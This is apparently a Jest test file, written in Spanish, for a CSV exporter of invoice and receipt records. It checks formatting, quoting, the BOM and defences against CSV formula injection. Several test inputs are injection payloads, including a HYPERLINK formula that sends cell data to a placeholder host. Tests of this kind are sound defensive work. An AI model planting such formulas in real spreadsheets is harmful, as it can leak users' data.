import { exportarCsv } from "../src/csv";
import type { DocumentoExtraido, OrigenRegistro, RegistroDocumento } from "../src/tipos";
import { boletaEjemplo, facturaReal } from "./fixtures/documentos";

const validacionOk = { ok: true, errores: [], advertencias: [], sugerencias: [] };

function registro(documento: DocumentoExtraido, procedencia: OrigenRegistro = "dispositivo"): RegistroDocumento {
  return {
    id: "r1",
    creadoEn: "2024-08-01T10:00:00.000Z",
    documento,
    validacion: validacionOk,
    procedencia,
    editadoPorUsuario: false,
  };
}

const ENCABEZADO =
  "fecha;folio;emisor;rutEmisor;tipoDocumento;procedencia;codigo;descripcion;cantidad;precioUnitario;subtotal;descuento;flete;netoLinea;impuestoEspecifico;neto;iva;total";

const sinBom = { conBom: false };

function lineas(csv: string): string[] {
  return csv.split("\r\n");
}

function conDescripcion(descripcion: string): DocumentoExtraido {
  return { ...boletaEjemplo, items: [{ ...boletaEjemplo.items[0], descripcion }] };
}

describe("exportarCsv", () => {
  it("la primera línea es el encabezado exacto", () => {
    expect(lineas(exportarCsv([registro(facturaReal)], sinBom))[0]).toBe(ENCABEZADO);
  });

  it("produce una fila por ítem, repitiendo la cabecera, y cada línea termina en CRLF", () => {
    const csv = exportarCsv([registro(facturaReal)], sinBom);
    const l = lineas(csv);
    expect(l).toHaveLength(8); // encabezado + 6 filas + cadena vacía final
    expect(l[7]).toBe("");
    expect(csv.endsWith("\r\n")).toBe(true);
    for (const fila of l.slice(1, 7)) {
      expect(fila.startsWith("2024-07-29;000123456;Distribuidora Ejemplo SpA;12345678-5;factura;dispositivo;")).toBe(true);
      expect(fila.endsWith(";25613;4866;33945")).toBe(true);
    }
  });

  it("escribe montos como enteros, null como celda vacía y la fecha en ISO", () => {
    const l = lineas(exportarCsv([registro(facturaReal)], sinBom));
    expect(l[1]).toBe(
      "2024-07-29;000123456;Distribuidora Ejemplo SpA;12345678-5;factura;dispositivo;;Producto A;1;11895;11895;2807;591;9679;;25613;4866;33945",
    );
  });

  it("un documento sin ítems produce una sola fila con las columnas de ítem vacías", () => {
    const l = lineas(exportarCsv([registro({ ...boletaEjemplo, items: [] })], sinBom));
    expect(l).toHaveLength(3);
    const esperado = ["2020-05-07", "", "Comercio Ejemplo", "12345678-5", "boleta", "dispositivo", ...Array(9).fill(""), "", "4790", "30000"];
    expect(l[1]).toBe(esperado.join(";"));
  });

  it("entrecomilla valores con separador, comillas o salto de línea, duplicando comillas", () => {
    const a = lineas(exportarCsv([registro(conDescripcion("a;b"))], sinBom))[1];
    expect(a).toContain(';"a;b";');
    const b = lineas(exportarCsv([registro(conDescripcion('di "hola"'))], sinBom))[1];
    expect(b).toContain(';"di ""hola"""');
    const c = lineas(exportarCsv([registro(conDescripcion("uno\ndos"))], sinBom))[1];
    expect(c).toContain(';"uno\ndos";');
  });

  it("antepone apóstrofo a texto que empieza con =, +, - o @", () => {
    for (const ini of ["=", "+", "-", "@"]) {
      const fila = lineas(exportarCsv([registro(conDescripcion(`${ini}CMD`))], sinBom))[1];
      expect(fila).toContain(`;'${ini}CMD;`);
    }
    const f = lineas(exportarCsv([registro(conDescripcion('=HYPERLINK("http://x")'))], sinBom))[1];
    expect(f).toContain(`;"'=HYPERLINK(""http://x"")";`);
  });

  it("aplica el apóstrofo a emisor, codigo y folio, pero no a los montos", () => {
    const doc: DocumentoExtraido = {
      ...boletaEjemplo,
      emisor: "=emisor",
      folio: "+folio",
      items: [{ ...boletaEjemplo.items[0], codigo: "@cod", descuento: -500 }],
    };
    const fila = lineas(exportarCsv([registro(doc)], sinBom))[1];
    const c = fila.split(";");
    expect(c[1]).toBe("'+folio");
    expect(c[2]).toBe("'=emisor");
    expect(c[6]).toBe("'@cod");
    expect(c[11]).toBe("-500");
  });

  it("protege rutEmisor y tipoDocumento aunque no tengan forma de RUT ni de tipo", () => {
    const doc: DocumentoExtraido = {
      ...boletaEjemplo,
      rutEmisor: '=HYPERLINK("http://x/?"&A1)',
      tipoDocumento: "=cmd" as DocumentoExtraido["tipoDocumento"],
    };
    const fila = lineas(exportarCsv([registro(doc)], sinBom))[1];
    expect(fila).toContain(`;"'=HYPERLINK(""http://x/?""&A1)";'=cmd;dispositivo;`);
  });

  it("protege fórmulas precedidas de espacio, tab o retorno de carro", () => {
    const celda = (descripcion: string) => lineas(exportarCsv([registro(conDescripcion(descripcion))], sinBom))[1].split(";")[7];
    expect(celda("\t=1+1")).toBe("'\t=1+1");
    expect(celda(" =1+1")).toBe("' =1+1");
    expect(celda("  @SUM(A1)")).toBe("'  @SUM(A1)");
    const conCr = exportarCsv([registro(conDescripcion("\r=1+1"))], sinBom);
    expect(conCr).toContain(`;"'\r=1+1";`);
  });

  it("aplica primero el apóstrofo y después las comillas", () => {
    const fila = lineas(exportarCsv([registro(conDescripcion("=a;b"))], sinBom))[1];
    expect(fila).toContain(`;"'=a;b";`);
  });

  it("los montos negativos no llevan apóstrofo y el texto inocuo no cambia", () => {
    const doc: DocumentoExtraido = {
      ...boletaEjemplo,
      emisor: "Comercio  Ejemplo ",
      items: [{ ...boletaEjemplo.items[0], descripcion: " Producto 1 - Caja", descuento: -500 }],
    };
    const c = lineas(exportarCsv([registro(doc)], sinBom))[1].split(";");
    expect(c[2]).toBe("Comercio  Ejemplo ");
    expect(c[7]).toBe(" Producto 1 - Caja");
    expect(c[11]).toBe("-500");
  });

  it("agrega BOM por defecto y no con conBom: false", () => {
    expect(exportarCsv([registro(facturaReal)]).startsWith("\uFEFF")).toBe(true);
    expect(exportarCsv([registro(facturaReal)], sinBom).startsWith("\uFEFF")).toBe(false);
  });

  it("separa con comas si se pide separador \",\"", () => {
    const l = lineas(exportarCsv([registro(facturaReal)], { separador: ",", conBom: false }));
    expect(l[0]).toBe(ENCABEZADO.replaceAll(";", ","));
    expect(l[1].startsWith("2024-07-29,000123456,Distribuidora Ejemplo SpA,")).toBe(true);
  });

  it("escribe la procedencia dispositivo, nube o manual", () => {
    const csv = exportarCsv(
      [registro(boletaEjemplo, "dispositivo"), registro(boletaEjemplo, "nube"), registro(boletaEjemplo, "manual")],
      sinBom,
    );
    const l = lineas(csv);
    expect(l[1].split(";")[5]).toBe("dispositivo");
    expect(l[2].split(";")[5]).toBe("nube");
    expect(l[3].split(";")[5]).toBe("manual");
  });

  it("una lista vacía produce solo la línea de encabezado", () => {
    expect(exportarCsv([], sinBom)).toBe(ENCABEZADO + "\r\n");
  });
});

describe("exportarCsv en inglés", () => {
  const lineasEn = () => lineas(exportarCsv([registro(facturaReal)], { conBom: false, idioma: "en" }));

  test("traduce los encabezados", () => {
    expect(lineasEn()[0]).toBe(
      "date;number;supplier;supplierTaxId;documentType;source;code;description;quantity;unitPrice;subtotal;discount;freight;lineNet;specificTax;net;vat;total",
    );
  });

  test("traduce el tipo de documento y el origen sin tocar los datos", () => {
    const celdas = lineasEn()[1].split(";");
    const original = lineas(exportarCsv([registro(facturaReal)], sinBom))[1].split(";");
    expect(celdas[4]).toBe("invoice");
    expect(["device", "cloud", "manual"]).toContain(celdas[5]);
    expect(celdas.slice(6)).toEqual(original.slice(6));
  });
});
